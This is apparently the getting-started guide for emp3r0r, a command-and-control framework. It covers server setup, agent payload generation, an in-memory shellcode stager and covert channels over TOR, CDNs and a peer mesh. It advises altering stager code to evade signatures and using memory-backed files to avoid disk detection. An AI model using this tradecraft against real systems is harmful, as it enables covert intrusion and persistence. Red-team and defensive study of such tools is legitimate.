# Getting Started with emp3r0r

## Overview

**emp3r0r** is a C2 framework that enables remote management of targets (agents) via a terminal UI.
It supports a variety of transport mechanisms for secure communication.

**Key Features**:

- Secure Transport: HTTP2 via TLS (`h2conn`), standard HTTP/1.1 (`plain_http`) for CDNs, KCP, and TOR.
- Cross-Platform: Supports Linux on all CPU architectures, Windows (386/amd64).
- Flexible Configuration: Customizable installation paths, agent generation, and communication methods.
- In-Memory File System (memfs): Virtual file system mapped via the `mem://` prefix for memory-backed, encrypted file operations. Highly recommended for staging payloads and temporary file storage to completely bypass on-disk detection.

> [!TIP]
> **Explore More**:
>
> - [Customizable Transport](Customizable-Transport): Detail your C2 paths and traffic shaping.
> - [Modules](Modules): Learn about the extensible module system and Linux BOF support.
> - [Linux Stager](Linux-Stager): Detailed guide on standard and shellcode stagers.
> - [Terminal UI](Terminal-UI): Master the emp3r0r console.

---

## Installation

> [!IMPORTANT]
> **Consistency Alert**: Mismatched C2 builds or session files will cause infrastructure failure. Use consistent deployments and `~/.emp3r0r` files.

### Option 1: Docker / Podman Deployment (Recommended)

Building and running emp3r0r using a containerized environment (Docker or Podman) is the recommended method. This ensures that all dependencies (such as Go and Zig) are clean and isolated.

```bash
# Clone the repository
git clone --depth=1 https://github.com/jm33-m0/emp3r0r.git && cd emp3r0r

# Step 1: Build the archive on the host using a throwaway container
# (If using Docker, replace 'podman' with 'docker')
podman run --rm -v .:/src:z -w /src/core golang:1.26.2 \
    /bin/bash -c "apt update && apt install -y sudo curl git jq tmux zstd libcap2-bin build-essential && ./build.sh --install"

# Step 2: Build the slim production image
podman build -t emp3r0r:latest .

# Run the server. Be sure to change your port mappings to fit your environment.
mkdir -p ~/.emp3r0r
podman run -it --rm --cap-add=NET_ADMIN --device /dev/net/tun:/dev/net/tun \
  -v "$HOME/.emp3r0r:/root/.emp3r0r" \
  -p 12345:12345 -p 13377:13377/udp \
  --name emp3r0r-server \
  emp3r0r:latest \
  server --c2-hosts 1.2.3.4 --http-port 12345 --operator-port 13377
```

### Option 2: Build from Source on Host

If you prefer to build from source directly on your host machine:

```bash
# Clone the repository
git clone https://github.com/jm33-m0/emp3r0r.git
cd emp3r0r/core

# Build and install
# This will install dependencies (like zig) and compile the project
./build.sh --install
```

### Custom Installation

By default, emp3r0r installs to `/usr/local/bin` and `/usr/local/lib/emp3r0r`.

To install in a custom directory:

```bash
export PREFIX=/custom/path
./build.sh --install
```

### Launch C2 UI

Ensure `tmux` is installed to view the terminal UI. On the first run, a server certificate is generated,
requiring input for the C2 server's name.

---

## Configuring and Running emp3r0r C2

### 1. Initialize the Server

Run the server command to set up the C2 listener and operator interface. You can specify the C2 domain/IP, port, and number of operator configs to generate.

```bash
emp3r0r server --c2-hosts 'your.domain.com' --port 12345 --operators 2
```

This command deploys emp3r0r with:

- HTTP2/TLS agent listener on a randomized port.
- WireGuard operator service.
- Operator mTLS server.

### 2. Connect as Operator

The server output will provide a connection command. Copy it and run it in a separate terminal (or tmux pane) to connect the client UI.

Replace `<C2_PUBLIC_IP>` with your server's IP if necessary:

```bash
emp3r0r client --c2-port 12345 \
    --server-wg-key 'server_wg_pubkey...' \
    --server-wg-ip '10.10.0.1' \
    --operator-wg-ip '10.10.0.2' \
    --operator-wg-key 'operator_wg_private_key...' \
    --c2-host <C2_PUBLIC_IP>
```

### Generate Agent Executables

Use `generate` from the console to build payloads with explicit transport and mesh options.

```bash
# From the emp3r0r console
generate --type linux_executable --arch amd64
```

- **Conditional C2**: Configure `PreflightURL`, `PreflightIntervalMin`, and `PreflightIntervalMax` in the generated runtime configuration.
- **P2P Mesh**: Use `--p2p` to enable the mesh stack for peer discovery and relay.
- **Gateway Mode**: Use `--p2p --direct-c2`.
- **Silent Node Mode**: Use `--p2p --peers <gateway_ip:gossip_port>` (requires at least one bootstrap peer).
- **Mesh Transport**: Use `--p2p-transport mtls` (default) or `--p2p-transport kcp`.
- Combine with `--proxy`, `--cdn`, or `--kcp` as needed. See `generate -h` for all flags.

The agent binary is saved under `~/.emp3r0r` (workspace default).

### 3. Recommended Execution: Shellcode Stager

On Linux targets, use the **`shellcode_stager`** for the best stealth. It loads the agent entirely in memory, avoiding disk artifacts.

**Key Advice**: Users are strongly advised to **modify the stager source code** (located in `core/modules/stager/` and `core/modules/shellcode_stager/`) before compilation to customize behavior and evade static signatures.

```bash
# From the emp3r0r console
shellcode_stager --DOWNLOAD_HOST <c2-ip> --DOWNLOAD_PORT 8080 --DOWNLOAD_PATH / --DOWNLOAD_KEY my_secret_key --MODULE_PATH "" --DOWNLOADER_MODULE_PATH "" --LISTENER_TYPE HTTP
```

See the [Linux Stager](Linux-Stager) page for detailed instructions on using and customizing stagers.

---

## Communication Methods

### HTTP2 via TLS (Default - Defeats JA3 Fingerprinting)

Secure communication using HTTP2 over TLS is enabled by default.

**Defeats JA3 Fingerprinting**: The traffic is obfuscated to avoid detection by SSL/TLS client fingerprinting techniques like JA3.

### KCP

**KCP**: A fast UDP tunnel with encryption.

#### To enable KCP

```bash
generate --cc 1.2.3.4 --kcp
```

### TOR (Onion Routing)

#### Setting Up a TOR Hidden Service

To use TOR with emp3r0r, set up a hidden service on your server.

Example TOR configuration (`/etc/tor/torrc`):

```conf
HiddenServiceDir /var/lib/tor/hidden_service/
HiddenServicePort 443 127.0.0.1:8000
```

Here, `8000` is the C2 port, and `443` is the hidden service port. **Note**: Keep port `443` as it’s hardcoded in emp3r0r for TOR.

After configuration, retrieve your onion domain:

```bash
sudo cat /var/lib/tor/hidden_service/hostname
```

This will give you the `.onion` address, for example: `cc.onion`.

#### Generating Agent for TOR

When generating the agent, use the TOR `.onion` address as the C2 server address:

```bash
generate --cc cc.onion --proxy "socks5://127.0.0.1:9050"
```

This ensures the agent connects through TOR. Ensure TOR proxy (`socks5://127.0.0.1:9050`) is running on the target system before launching the agent.

#### Running Agent with TOR

By default, the agent uses the local TOR proxy at `127.0.0.1:9050`. Run the TOR proxy and then start the agent:

```bash
./agent
```

### CDN via Websocket

#### Setting Up CDN

To use CDN, first configure a CDN provider (e.g., Cloudflare) to forward websocket traffic to your C2 server.

The typical architecture looks like this:

```text
agent -> socks5 -> CDN -> Nginx -> emp3r0r websocket server -> CC
```

Nginx should proxy websocket traffic to the emp3r0r C2 server. Example Nginx config:

```conf
location /emp3r0r {
    proxy_pass http://127.0.0.1:9000/ws;
    proxy_redirect off;
    proxy_http_version 1.1;
    proxy_set_header Upgrade $http_upgrade;
    proxy_set_header Connection "upgrade";
    proxy_set_header Host $http_host;

    # Show real IP
    proxy_set_header X-Real-IP $remote_addr;
    proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
}
```

#### Generating Agent for CDN

When generating the agent, keep `--cc` as the real C2 address and use `--cdn` for the websocket CDN path:

```bash
generate --type linux_executable --arch amd64 --cc your.domain.com --c2-channel-mode plain_http
```

#### Running the C2 Server with CDN Support (websocket wrapper only)

On your C2 server, enable CDN support using the following command:

```bash
emp3r0r --cdn2proxy (Deprecated in v4, use plain_http mode directly)
```

Here, `9000` is the websocket server's listening port.

### CDN via plain_http (No websocket bridge)

You can also use CDN/reverse-proxy directly with the HTTP/1.1 wrapper:

```bash
generate --type linux_executable --arch amd64 --cc your.domain.com \
    --c2-channel-mode plain_http
```

In this mode, `--cdn2proxy` is not required.

### Upstream Proxy

#### Proxy Support

emp3r0r agents can connect to the C2 server through upstream proxies, including HTTP or SOCKS proxies. Set the proxy address when generating the agent.

---

## Agent Options and Features

### Conditional C2 & Hybrid Mode

**What it is**:
Conditional C2 (Hybrid Mode) transforms the agent's communication behavior from a persistent connection (Stream Mode) to a specialized beaconing pattern. Instead of maintaining a noisy, constant connection to the C2 server, the agent periodically checks a "Preflight" URL (e.g., a specific resource on a CDN or a compromised site) to see if it should "wake up".

**Why use it**:

1.  **Stealth**: Drastically reduces network noise. An idle agent only makes infrequent, innocent-looking HTTP requests (Preflight Checks).
2.  **Safety**: Even if the C2 server is offline or blocked, the agent remains dormant and safe, only attempting to connect when the condition is met.
3.  **Hybrid Efficiency**: When an operator is active and needs to work, the agent switches to **Stream Mode** (HTTP2 persistent connection) for real-time responsiveness. When the operator disconnects, the agent automatically reverts to the stealthy beaconing mode.

**How it works**:

1.  **Beaconing**: The agent sends a `PreflightRequest` to the configured `PreflightURL` at random intervals (defined by `PreflightIntervalMin` and `PreflightIntervalMax`).
2.  **Validation**:
    - **Standalone Mode**: If using `emp3r0r-preflight` tool, it always returns "Allow".
    - **Integrated Mode**: The C2 server checks if **any operator is currently connected**. If yes, it returns success.
3.  **Activation**: On success, the agent establishes the full C2 tunnel. On failure/timeout (no operator), it goes back to sleep.

- **Configuration**: Set `PreflightURL`, `PreflightIntervalMin`, and `PreflightIntervalMax` in the generated runtime configuration.
- **Standalone Mode**: Use `emp3r0r-preflight` to host a Conditional C2 server that always allows connections (for testing).
- **Integrated Mode**: The C2 server handles these requests natively.

### P2P Mesh Network

Agents can form a secure, decentralized mesh network using a gossip protocol (memberlist) for peer discovery. This allows "Silent Nodes" (agents without direct internet access) to route traffic through "Gateway" agents (agents with direct C2 access).

- **Discovery**: Uses hashicorp/memberlist-based gossip (AES-encrypted).
- **Transport**: Pluggable via the transport registry (`P2PTransport` config key). Default: `mtls` — camouflage TLS 1.3 appearance with inner AES-GCM protection. Also available: `kcp` (reliable UDP).
- **Relay**: Agents act as relays for each other, forming a resilient network.
- **Security**: Relaying requires a C2-signed `AgentToken`; the inner layer is always AES-GCM end-to-end encrypted.

### DNS over HTTPS (DoH)

Agents can use DNS over HTTPS to securely resolve domain names for C2 connections.

## Advanced Features

### Bring2CC: Reverse Tunneling for Isolated Targets (SSH + KCP)

This feature allows one connected agent to proxy another agent (which cannot directly connect to C2) by acting as an intermediary.

#### Example Command

```bash
use bring2cc
set target 192.168.1.10
```

---

## Running Agents

### Direct Connection (Defeats JA3 Fingerprinting)

Run the agent binary directly on the target system:

```bash
./agent
```

### TOR Connection

Start a TOR proxy on the target system, and then run the agent:

```bash
./agent
```

### CDN Connection

Use your domain name as the C2 server and specify the CDN proxy when generating the agent:

```bash
generate --type linux_executable --arch amd64 --cc your.domain.com --c2-channel-mode plain_http

```
